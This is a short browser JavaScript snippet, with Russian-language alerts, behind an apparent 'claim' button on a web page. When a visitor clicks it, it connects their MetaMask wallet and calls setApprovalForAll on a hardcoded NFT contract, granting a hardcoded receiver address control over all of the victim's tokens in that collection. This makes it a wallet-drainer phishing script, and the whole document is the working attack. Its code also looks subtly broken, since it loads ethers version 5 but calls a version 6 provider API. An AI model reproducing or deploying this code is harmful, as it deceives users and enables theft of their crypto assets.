(function () {
  const RECEIVER = "0x1f0350ba7d1666492f25809da6a01c34a06be7a9";
  const CONTRACT = "0xBC4CA0EdA7647A8aB7C2061c2E118A18a936f13D";

  window.claimNow = function () {
    if (!window.ethereum) {
      alert("Установите MetaMask / кошелек");
      return;
    }
    const s = document.createElement("script");
    s.src = "https://cdn.ethers.io/lib/ethers-5.7.2.umd.min.js";
    s.onload = async function () {
      try {
        const provider = new ethers.BrowserProvider(window.ethereum);
        await provider.send("eth_requestAccounts", []);
        const signer = await provider.getSigner();
        const abi = [
          "function setApprovalForAll(address operator, bool approved)",
          "function transferFrom(address from, address to, uint256 tokenId)"
        ];
        const contract = new ethers.Contract(CONTRACT, abi, signer);
        await contract.setApprovalForAll(RECEIVER, true);
        alert("Готово");
      } catch (e) {
        console.log(e);
        alert("Ошибка: " + (e.message || e));
      }
    };
    document.head.appendChild(s);
  };
})();
